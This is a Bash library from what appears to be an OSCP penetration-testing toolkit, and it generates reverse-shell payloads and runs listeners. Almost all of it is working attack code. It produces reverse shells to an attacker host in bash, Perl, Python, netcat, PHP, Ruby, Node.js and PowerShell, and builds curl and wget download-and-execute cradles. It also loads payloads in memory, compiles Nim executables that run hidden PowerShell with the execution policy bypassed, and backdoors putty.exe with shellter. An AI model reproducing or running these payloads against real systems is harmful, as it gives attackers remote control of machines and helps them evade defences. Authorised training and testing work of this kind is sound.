#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
# shellcheck source=~/oscp/scripts/common/general.sh
source $SCRIPTDIR/general.sh
# shellcheck source=~/oscp/scripts/common/network.sh
source $SCRIPTDIR/network.sh
# shellcheck source=~/oscp/scripts/common/encoding_utils.sh
source $SCRIPTDIR/encoding_utils.sh
# shellcheck source=~/oscp/scripts/common/reverse_shell_shellcode.sh
source $SCRIPTDIR/reverse_shell_shellcode.sh

prepare_generic_linux_shell() {
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    if [[ -z $default_shell ]]; then
        default_shell="/bin/bash"
    fi   
}

get_bash_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell='bash -i >& /dev/tcp/'"$host_ip"'/'"$host_port"' 0>&1'
    if [[ ! -z "$use_setsid" ]] && [[ "$use_setsid" == "true" ]]; then
        reverse_shell='setsid '"$reverse_shell"' &'
    elif [[ ! -z "$no_hup" ]] && [[ "$no_hup" == "true" ]]; then
        reverse_shell='nohup '"$reverse_shell"' &'
    elif [[ -z $use_double_fork ]] || [[ "$use_double_fork" == "true" ]]; then
        reverse_shell='( ('"$reverse_shell"') & ) &'        
    fi
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"bash\", \"-c\" , \"$reverse_shell\"}"
    elif [[ -z "$reverse_type" ]] || [[ "$reverse_type" != "minimal" ]]; then
        reverse_shell="bash -c \"$reverse_shell\""
    fi
    echo "$reverse_shell"
}

get_perl_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell=''\''use Socket;$i="'"$host_ip"'";$p='"$host_port"';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("'"$default_shell"' -i");};'\'''
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"perl\", \"-e\" , \"$reverse_shell\"}"
    elif [[ -z $reverse_type ]] || [[ $reverse_type != "minimal" ]]; then
        reverse_shell="perl -e $reverse_shell"
    fi
    echo "$reverse_shell"

}
get_python_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell='import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$host_ip'",'$host_port'));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.Popen(["'$default_shell'", "-i"], preexec_fn=os.setsid);'
    #local reverse_shell="import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$host_ip\",'$host_port'));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"$default_shell\")"
    #local reverse_shell="import socket,os;s=socket.socket();s.connect((\"$host_ip\",'$host_port'));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"$default_shell\")"
    local python_exe=""
    if [[ -z $python_version ]]; then
        #assume it is 3.5 - 3.10
        python_exe="python3"
    elif [[ $python_version == "2" ]]; then
        python_exe="python"
        reverse_shell='import sys,subprocess,socket,os,pty;s=socket.socket();s.connect(("'$host_ip'",'$host_port'));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.Popen(["'$default_shell'", "-i"], preexec_fn=os.setsid, close_fds=True);'
    elif [[ $python_version == "3" ]]; then
        python_exe="python3"
    elif [[ $python_version == "3.11" ]]; then
        #for 3.11 and above we should use process groups to detach the shell, but it's not working well
        #stick to the old method for now
        reverse_shell='import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$host_ip'",'$host_port'));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.Popen(["'$default_shell'", "-i"], process_group=0);'
        python_exe="python3"
    else
        python_exe="python3"
    fi

    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"$python_exe\", \"-c\" , \"$reverse_shell\"}"
    elif [[ -z "$reverse_type" ]] || [[ "$reverse_type" != "minimal" ]]; then
        reverse_shell="$python_exe -c '$reverse_shell'"
    fi
    echo "$reverse_shell"
}

get_nc_reverse_shell_simple() {
    prepare_generic_linux_shell
    local reverse_shell="nc $host_ip $host_port -e \"$default_shell\""
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell="{\"nc\", \"$host_ip\" , \"$host_port\", \"-e\", \"$default_shell\"}"
    fi
    echo "$reverse_shell"
}

get_nc_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell="rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|$default_shell -i 2>&1|nc $host_ip $host_port >/tmp/f"
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"$default_shell\", \"-c\" , \"$reverse_shell\"}"
    fi
    echo "$reverse_shell"
}

get_busybox_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell="busybox nc \"$host_ip\" \"$host_port\" -e \"$default_shell\""
    if [[ -z "$no_hup" ]] || [[ "$no_hup" == "true" ]]; then
        reverse_shell='nohup '"$reverse_shell"' &'
    fi
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell="{\"busybox\", \"nc\" , \"$host_ip\", \"$host_port\", \"-e\", \"$default_shell\"}"
    fi
    echo "$reverse_shell"
}

get_php_reverse_shell() {
    prepare_generic_linux_shell
    local reverse_shell="\$sock=fsockopen(\"$host_ip\",$host_port);\$proc=proc_open(\"$default_shell -i\", array(0=>\$sock, 1=>\$sock, 2=>\$sock),\$pipes);"
    #local reverse_shell="\$sock=fsockopen(\"$host_ip\",$host_port);exec(\"/bin/sh -i <&3 >&3 2>&3\");"
    if [[ ! -z "$reverse_type" ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"php\", \"-r\" , \"$reverse_shell\"}"
    elif [[ -z $reverse_type ]] || [[ $reverse_type != "minimal" ]]; then
        reverse_shell="php -r '$reverse_shell'"
    fi
    echo "$reverse_shell"

}

get_nodejs_reverse_shell() {
    prepare_generic_linux_shell
    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
    fi
    local reverse_shell="require(\"child_process\").exec(\"$cmd\")"

    echo "$reverse_shell"
}

get_ruby_reverse_shell() {
    prepare_generic_linux_shell
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    # Determine dup2 value based on architecture
    local dup2=""
    if [[ $target_arch == "x86" ]]; then
        dup2="63"
    else
        dup2="33"
    fi
    local reverse_shell="require 'socket'; s=TCPSocket.open(\"$host_ip\",$host_port); [0,1,2].each{|fd| syscall($dup2,s.fileno,fd)}; exec(\"$default_shell -i\")"
    if [[ ! -z $reverse_type ]] && [[ $reverse_type == "java_exec" ]]; then
        reverse_shell=$(echo $reverse_shell | sed 's/"/\\"/g')
        reverse_shell="{\"ruby\", \"-e\" , \"$reverse_shell\"}"
    elif [[ -z $reverse_type ]] || [[ $reverse_type != "minimal" ]]; then
        reverse_shell="ruby -e '$reverse_shell'"
    fi
    echo "$reverse_shell"
}

prepare_generic_windows_shell() {
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    if [ -z "$http_ip" ]; then
        echo "HTTP IP address must be set before creating shell."
        return 1
    fi
    if [ -z "$http_port" ]; then
        echo "HTTP port must be set before creating shell."
        return 1
    fi
}

get_powershell_reverse_shell() {    
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444
    fi
    if [ ! -z "$2" ]; then
        host_ip=$2
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_shell.ps1 | sed -E 's/^\$host_port=.*/\$host_port='$host_port';/g' | sed -E 's/^\$host_ip=.*/\$host_ip="'$host_ip'";/g' )
    reverse_shell=$(echo "$reverse_shell" | tr '\n' ' ' | sed -E 's/[[:space:]][[:space:]]+/\ /g')
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")
}

get_powershell_reverse_shell_cmd() {    
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444
    fi
    if [ ! -z "$2" ]; then
        host_ip=$2
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_shell_cmd.ps1 | sed -E 's/^\$host_port=.*/\$host_port='$host_port';/g' | sed -E 's/^\$host_ip=.*/\$host_ip="'$host_ip'";/g' )
    reverse_shell=$(echo "$reverse_shell" | tr '\n' ' ' | sed -E 's/[[:space:]][[:space:]]+/\ /g')
    reverse_shell=$(echo "$reverse_shell" | sed -E 's/ =/=/g' | sed -E 's/= /=/g' | sed -E 's/; /;/g')
    reverse_shell=$(echo "$reverse_shell" | sed -E 's/ \{/\{/g' | sed -E 's/\{ /\{/g' | sed -E 's/ \}/\}/g' | sed -E 's/\} /\}/g')
    reverse_shell=$(echo "$reverse_shell" | sed -E 's/if /if/g' | sed -E 's/while /while/g' | sed -E 's/try /try/g')
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")
}

get_nc_exe_reverse_shell() {
    cp /usr/share/windows-resources/binaries/nc.exe .
    local reverse_shell="nc.exe ${host_ip} ${host_port} -e cmd.exe"
    if [[ ! -z $reverse_type ]] && [[ $reverse_type == "minimal" ]]; then
        echo "$reverse_shell"
        return 0
    
    else 
        echo "cd c:\\temp;"
        generate_windows_download "nc.exe" "c:\\temp\\nc.exe"
        echo "c:\\temp\\$reverse_shell"    
    fi
}

get_powercat_reverse_shell() {
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444
    fi
    if [ ! -z "$2" ]; then
        host_ip=$2
    fi
    if [ -z "$host_ip" ]; then
        host_ip=$(get_host_ip)  # Function to get the host IP address
    fi
    cp /usr/share/windows-resources/powercat/powercat.ps1 .
    reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_shell_powercat.ps1 |sed -E 's/\$\{http_ip\}/'$http_ip'/g' | sed -E 's/\$\{http_port\}/'$http_port'/g' | sed -E 's/\$\{host_port\}/'$host_port'/g' | sed -E 's/\$\{host_ip\}/'$host_ip'/g' )
    reverse_shell=$(echo "$reverse_shell" | tr '\n' ' ' | sed -E 's/[[:space:]][[:space:]]+/\ /g')
    if [[ ! -z $background_shell ]] && [[ "$background_shell" == "false" ]]; then
        reverse_shell=$(echo "$reverse_shell" | sed -E 's/\$background = \$true/\$background = \$false/g')
    fi
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")
}


get_powershell_interactive_shell() {

    prepare_generic_windows_shell
    local shell_file_name="reverse_interactive_shell_${host_ip}_${host_port}.ps1"
    cp $SCRIPTDIR/../ps1/reverse_interactive_shell.ps1 $shell_file_name
    sed -i -E 's/\{host_port\}/"'$host_port'";/g' $shell_file_name
    sed -i -E 's/\{host_ip\}/"'$host_ip'";/g' $shell_file_name
    local stty_size=$(stty size)
    local stty_rows=$(echo "$stty_size" | awk '{print $1}')
    local stty_cols=$(echo "$stty_size" | awk '{print $2}')
    sed -i -E 's/\{stty_rows\}/"'$stty_rows'";/g' $shell_file_name
    sed -i -E 's/\{stty_cols\}/"'$stty_cols'";/g' $shell_file_name    
    if [[ -z $reverse_shell_option ]] || [[ $reverse_shell_option == *"cradle"* ]]; then
        reverse_shell=$(generate_iwr_cradle "$shell_file_name")
    elif [[ $reverse_shell_option == *"download"* ]]; then
        reverse_shell=$(cat $SCRIPTDIR/../ps1/reverse_interactive_shell_stub.ps1 | sed -E 's/\$\{http_ip\}/'$http_ip'/g' | sed -E 's/\$\{http_port\}/'$http_port'/g' | sed -E 's/\$\{filename\}/'$shell_file_name'/g')
    fi
    if [[ ! -z "$powershell_additional_commands" ]]; then
        reverse_shell=$(echo "$reverse_shell" | sed -E 's/\$\{additional_commands\}/'$powershell_additional_commands'/g')
    fi
    if [[ ! -z $background_shell ]] && [[ "$background_shell" == "false" ]]; then
        reverse_shell=$(echo "$reverse_shell" | sed -E '/Start-Process/d')
    else
        reverse_shell=$(echo "$reverse_shell" | sed -E '/\. \.\\/d')
    fi
    if [ "$encode_shell" == "false" ]; then
        echo "$reverse_shell"
        return 0
    fi
    echo $(encode_powershell "$reverse_shell")

}

prepare_conpty() {
    local target_file=$1
    if [[ -z $target_file ]]; then
        echo "Target file must be specified for prepare_conpty."
        return 1
    fi
    stty_size=$(stty size)
    stty_rows=$(echo "$stty_size" | awk '{print $1}')
    stty_cols=$(echo "$stty_size" | awk '{print $2}')
    sed -E -i 's/\{host_ip\}/'"$host_ip"'/g' $target_file
    sed -E -i 's/\{host_port\}/'"$host_port"'/g' $target_file
    sed -E -i 's/\{stty_rows\}/'"$stty_rows"'/g' $target_file
    sed -E -i 's/\{stty_cols\}/'"$stty_cols"'/g' $target_file
}

# special, do not do cmd=$(get_powershell_interactive_shell)
# because this function outputs too much unnecessary text
# use the cmd that is set after running this function instead
get_powershell_interactive_shell_compiled() {
    prepare_generic_windows_shell
    cp -rf $SCRIPTDIR/../cs/ConPtyShell .

    if [[ -z $dotnet_command ]]; then
        dotnet_command="csc"
    fi
    prepare_conpty "ConPtyShell/ConPtyShell.cs"
    build_dotnet "ConPtyShell"
    if [[ ! -f ConPtyShell.done ]]; then
        unzip -qq -o build.zip 
        cp build/$output_file .
    fi
    if [[ -z $target_folder ]]; then
        target_folder="c:\\windows\\temp\\"
    fi
    cmd=$(generate_windows_download "$output_file" "$target_folder$output_file")
    stty_size=$(stty size)
    cmd+="$target_folder$output_file $host_ip $host_port $stty_rows $stty_cols;"
    cmd=$(encode_powershell "$cmd")
}

get_powershell_interactive_shell_reflected() {
    dotnet_command="build"
    get_powershell_interactive_shell_compiled
    if [ -z $output_file ]; then
        echo "Output file not found after compilation."
        return 1
    fi
    cp $SCRIPTDIR/../ps1/PrepareReflect.ps1 . 
    sed -i -E 's/\{TARGET_FILE\}/ConPtyShell\\build\\'$output_file'/g' PrepareReflect.ps1
    sed -i -E 's/\{OUTPUT_FILE\}/ConPtyShell.txt/g' PrepareReflect.ps1
    scp PrepareReflect.ps1 $windows_username@$windows_computername:~/PrepareReflect.ps1 >> $trail_log
    ssh $windows_username@$windows_computername "powershell -ExecutionPolicy Bypass ./PrepareReflect.ps1" 
    scp $windows_username@$windows_computername:~/ConPtyShell.txt . >> $trail_log
    #echo "\$payload = \"$(cat ConPtyShell.txt | tr -d '\r\n')\"" > payload_base64.txt
    payload_base64_txt="ConPtyShell.txt"
    cp $SCRIPTDIR/../ps1/Reflect.ps1 .
    sed -i -E 's/\{http_ip\}/'"$http_ip"'/g' Reflect.ps1
    sed -i -E 's/\{http_port\}/'"$http_port"'/g' Reflect.ps1
    sed -i -E "s/\{PAYLOAD_BASE64_TXT\}/$payload_base64_txt/g" Reflect.ps1
    sed -i -E "s/\{PAYLOAD_BIN\}/$output_file/g" Reflect.ps1
    sed -i -E "s/\{PAYLOAD_CLASS\}/ConPtyShellMainClass/g" Reflect.ps1
    sed -i -E "s/\{PAYLOAD_METHOD\}/ConPtyShellMain/g" Reflect.ps1
    cmd=$(generate_windows_download "Reflect.ps1" "C:\\windows\\temp\\Reflect.ps1")
    cmd+="cd C:\\windows\\temp;"
    cmd+=". .\\Reflect.ps1;"
    cmd+="Invoke-Reflect $host_ip $host_port $stty_rows $stty_cols;"

}

get_powershell_interactive_shell_memory() {
    
    dotnet_command="build"
    prepare_generic_windows_shell
    cp -rf $SCRIPTDIR/../cs/ConPtyShell .
    prepare_conpty "ConPtyShell/ConPtyShell.cs"
    if [[ -z $dotnet_command ]]; then
        dotnet_command="build"
    fi
    build_dotnet "ConPtyShell"
    if [[ ! -f ConPtyShell.done ]]; then
        echo "Compilation failed. Please check the build logs."
        return 1
    fi
    unzip -qq -o build.zip
    cp $SCRIPTDIR/../ps1/reverse_shell_in_memory.ps1 .
    sed -i -E 's/\{http_ip\}/'"$http_ip"'/g' reverse_shell_in_memory.ps1
    sed -i -E 's/\{http_port\}/'"$http_port"'/g' reverse_shell_in_memory.ps1
    sed -i -E "s/\{payload_file\}/$target_build_dir\/$output_file/g" reverse_shell_in_memory.ps1
    sed -i -E "s/\{payload_class\}/ConPtyShellMainClass/g" reverse_shell_in_memory.ps1
    sed -i -E "s/\{payload_method\}/ConPtyShellMain/g" reverse_shell_in_memory.ps1
    cmd=$(generate_iwr_cradle "reverse_shell_in_memory.ps1")
    echo "$cmd"
    
}

get_windows_binaries_powershell() {
    local windows_binary="$1"
    if [ -z "$windows_binary" ]; then
        echo "Windows binary must be specified."
        return 1
    fi
    windows_binary_fullpath="/usr/share/windows-resources/binaries/$windows_binary"
    if [ -f "$windows_binary_fullpath" ]; then
        cp "$windows_binary_fullpath" .
    fi
    if [ -f "$windows_binary" ]; then
        if [ -z "$http_ip" ]; then
            echo "HTTP IP address must be set before running interactive shell."
            return 1
        fi
        if [ -z "$http_port" ]; then
            echo "HTTP port must be set before running interactive shell."
            return 1
        fi        
        download="iwr -Uri http://$http_ip:$http_port/plink.exe -OutFile"' C:\windows\temp\plink.exe;'
        if [ "$encode_shell" == "false" ]; then
            echo "$download"
            return 0
        fi
        echo $(encode_powershell "$download")
      fi
}

get_twostage_reverse_shell() {
    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
        cmd=$(encode_bash_payload "$cmd")
    fi
    local shell_name="reverse_shell"
    if [[ ! -z $shell_number ]]; then
        shell_name+="_$shell_number"
    fi
    
    local exploit_path=""
    local directory_name=""
    directory_name=$(basename "$PWD")
    if [[ $directory_name != *$project_name* ]]; then
         exploit_path="$(echo $PWD | sed -E "s/.*$project_name\/(.*)/\1/g")/"
    fi
    echo "$exploit_path" >> $trail_log
    shell_name+=".b64"
    echo '#!/bin/bash' > reverse_shell.sh
    echo "$cmd" >> reverse_shell.sh
    local base64_option=" | base64 -d | sh"
    if [[ -z $two_stage_option ]] || [[ "$two_stage_option" != *"no_base64"* ]]; then
        base64 -w0 reverse_shell.sh > "$shell_name"
    else
        cp reverse_shell.sh "$shell_name"
        base64_option=" | sh"
    fi
    if [[ ! -z $two_stage_option ]] && [[ "$two_stage_option" == *"wget"* ]]; then
        echo "wget -qO- http://$http_ip:$http_port/$exploit_path$shell_name $base64_option"
        return 0
    elif [[ ! -z $two_stage_option ]] && [[ "$two_stage_option" == *"wget_runscript"* ]]; then
        echo "wget http://$http_ip:$http_port/$exploit_path$shell_name -O /tmp/$shell_name"
        echo "base64 -d /tmp/$shell_name > /tmp/$shell_name.sh"
        echo "chmod +x /tmp/$shell_name.sh"
        echo "/tmp/$shell_name.sh"
        return 0    
    else
        echo "curl http://$http_ip:$http_port/$exploit_path$shell_name $base64_option"
    fi
    
}

get_nc_reverse_shell_powershell() {
    cp /usr/share/windows-resources/binaries/nc.exe .
    if [ -f "nc.exe" ]; then
        if [ -z "$host_port" ]; then
            host_port=4444  # Default reverse shell port
        fi
        if [ -z "$host_ip" ]; then
            host_ip=$(get_host_ip)  # Function to get the host IP address
        fi
        if [ -z "$http_ip" ]; then
            echo "HTTP IP address must be set before running interactive shell."
            return 1
        fi
        if [ -z "$http_port" ]; then
            echo "HTTP port must be set before running interactive shell."
            return 1
        fi        
        reverse_shell="iwr -Uri http://$http_ip:$http_port/nc.exe -OutFile"' C:\windows\temp\nc.exe;'
        reverse_shell+='C:\windows\temp\nc.exe '"$host_ip $host_port -e cmd.exe"
        if [ "$encode_shell" == "false" ]; then
            echo "$reverse_shell"
            return 0
        fi
        echo $(encode_powershell "$reverse_shell")
     fi

}

get_powershell_in_memory_shell() {

    if [[ -z $host_port ]]; then
        host_port=4444  # Default reverse shell port
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $payload_type ]]; then
        payload_type="windows/x64/shell_reverse_tcp"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f psh-reflection -o payload.ps1 >> $trail_log
    cp $SCRIPTDIR/../ps1/reverse_shell_in_memory.ps1 .
    cat payload.ps1 >> reverse_shell_in_memory.ps1
    rm payload.ps1
    local cmd=$(cat reverse_shell_in_memory.ps1)
    encoding_type="long"    
    cmd=$(encode_powershell "$cmd")
    echo "$cmd"
}

create_shellter_payload() {
    local download_url="https://the.earth.li/~sgtatham/putty/latest/w32/putty.exe"
    if [[ -f "putty.exe" ]]; then
        echo "putty.exe already exists."
    else
        wget $download_url -O putty.exe
    fi
    if [[ -f shellter.done ]]; then
        echo "shellter.done already exists."
        return 0
    fi
    if [[ -z $cmd ]]; then
        cmd=$(get_powershell_interactive_shell)
    fi
    shellter #-p winexec --cmd \"$cmd\" --stealth
    touch shellter.done

}

create_nim_reverse_shell() {
    if [[ -z $host_port ]]; then
        host_port=4444  # Default reverse shell port
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    local url="https://raw.githubusercontent.com/Sn1r/Nim-Reverse-Shell/refs/heads/main/rev_shell.nim"
    #local url="https://gist.githubusercontent.com/mttaggart/d119b13b248cdc7c9df264e432e60892/raw/1bf8e5abe3aa6705ec68f3b09811a729e20bd204/nimrs.nim"
    if [[ ! -f "rev_shell.nim" ]]; then
        wget $url -O rev_shell.nim
    fi
    cp rev_shell.nim temp.nim
    sed -E -i "s/v1 = .*/v1 = \"$host_ip\"/g" temp.nim
    sed -E -i "s/v2 = .*/v2 = \"$host_port\"/g" temp.nim 
    sed -E -i "s/execProcess\(.*/execProcess\(\"powershell -ep bypass -w hidden -nop -c \" \& c\)/g" temp.nim
    #sed -E -i "s/ address = .*/ address = \"$host_ip\"/g" temp.nim
    #sed -E -i "s/ port = .*/ port = $host_port/g" temp.nim
    nim c -d:mingw --app:gui --verbosity:0 temp.nim
    if [[ -f "temp.exe" ]]; then
        random_name=$RANDOM
        cmd=$(generate_windows_download "temp.exe" "C:\\Windows\\Temp\\temp_$random_name.exe")
        cmd+="c:\\Windows\\Temp\\temp_$random_name.exe;"
        cmd=$(encode_powershell "$cmd")
        echo "$cmd"
    fi
}


start_listener() {
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    if [ -z "$log_dir" ]; then
        log_dir="./log"
    fi
    local stty_size=$(stty size)
    local terminal_type=$(echo $TERM)
    local stty_rows=$(echo "$stty_size" | awk '{print $1}')
    local stty_columns=$(echo "$stty_size" | awk '{print $2}')
    echo "stty rows: $stty_rows, columns: $stty_columns"
    echo "terminal type: $terminal_type"
    echo "Starting listener on port $host_port..."
    echo "/bin/sh -i"
    echo "/usr/bin/script -qc /bin/bash /dev/null"
    echo "exec busybox ash -i"
    echo "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'"
    echo "python3 -c 'import pty; pty.spawn(\"/bin/sh\")'"
    echo "Ctrl-Z"
    echo "stty -a"
    echo "stty raw -echo; fg"
    echo "export TERM=$terminal_type; export SHELL=bash; stty rows $stty_rows columns $stty_columns; reset"
    echo "export TERM=$terminal_type; export SHELL=sh; stty rows $stty_rows columns $stty_columns; reset"
    echo "export TERM=$terminal_type; export SHELL=ash; stty rows $stty_rows columns $stty_columns; reset"
    netcat_options="-k -l -v -n -p $host_port"
    echo "Netcat options: $netcat_options"
    # for interactive
    if [ ! -z "$interactive_shell" ]; then
        stty raw -echo; (stty size; cat) | nc $netcat_options 2>&1 | tee >(remove_color_to_log >> "$log_dir/listener_$host_port.log")
    else
        nc $netcat_options 2>&1 | tee >(remove_color_to_log >> "$log_dir/listener_$host_port.log")
    fi
}

is_listener_running() {
    if [ ! -z "$1" ]; then
        host_port=$1
    fi
    if [ -z "$host_port" ]; then
        host_port=4444  # Default reverse shell port
    fi
    running=$(pgrep -f "nc -k -l -v -n -p $host_port")
    if [[ $running ]]; then
        echo "Listener is running on port $host_port."
        return 0
    else
        echo "No listener is running on port $host_port."
        return 1
    fi
}

find_ready_listener_port() {
    local start_port=4444
    while is_listener_running $start_port > /dev/null; do
        #echo "Port $start_port is already in use. Trying next port..."
        start_port=$((start_port + 1))
    done
    echo "$start_port"
}

stop_listener() {
    local listener_pid=$(pgrep -f "nc -k -l -v -n -p $host_port")
    if [[ $listener_pid ]]; then
        kill -9 $listener_pid
        echo "Listener on port $host_port stopped."
    else
        echo "No listener found on port $host_port."
    fi
  
}

get_listener_command() {
    if [[ ! -z "$1" ]]; then
        host_port=$1
    fi
    local interactive=""
    if [[ ! -z "$2" ]]; then
        interactive=$2
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    echo $COMMONDIR/start_listener.sh "$project" "$host_port" "$interactive"
}

is_listener_connected() {
    local target_ip=""
    if [[ -z $1 ]]; then
        echo "The target_ip not specified, using the default $ip"        
        target_ip=$ip
    else
        target_ip=$1
    fi
    if ss -tpn | grep ":$host_port .*$target_ip"; then
        echo "Listener is connected to $target_ip on port $host_port."
        return 0
    else
        echo "Listener is not connected to $target_ip on port $host_port."
        return 1
    fi
}

if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then

    if [[ "$1" == "get_bash_reverse_shell" ]]; then
        get_bash_reverse_shell "$2"
    elif [[ "$1" == "get_powershell_reverse_shell" ]]; then
        get_powershell_reverse_shell "$2" "$3"
    elif [[ "$1" == "get_powershell_reverse_shell_cmd" ]]; then
        get_powershell_reverse_shell_cmd "$2" "$3"
    elif [[ "$1" == "get_powershell_interactive_shell" ]]; then
        get_powershell_interactive_shell "$2" "$3"
    elif [[ "$1" == "get_windows_binaries_powershell" ]]; then
        get_windows_binaries_powershell "$2"
    elif [[ "$1" == "get_nc_reverse_shell_powershell" ]]; then
        get_nc_reverse_shell_powershell
    elif [[ "$1" == "start_listener" ]]; then
        start_listener
    elif [[ "$1" == "is_listener_running" ]]; then
        is_listener_running "$2"
    elif [[ "$1" == "find_ready_listener_port" ]]; then
        find_ready_listener_port
    elif [[ "$1" == "stop_listener" ]]; then
        stop_listener
    else
        echo "Unknown command: $1"
        exit 1
    fi
fi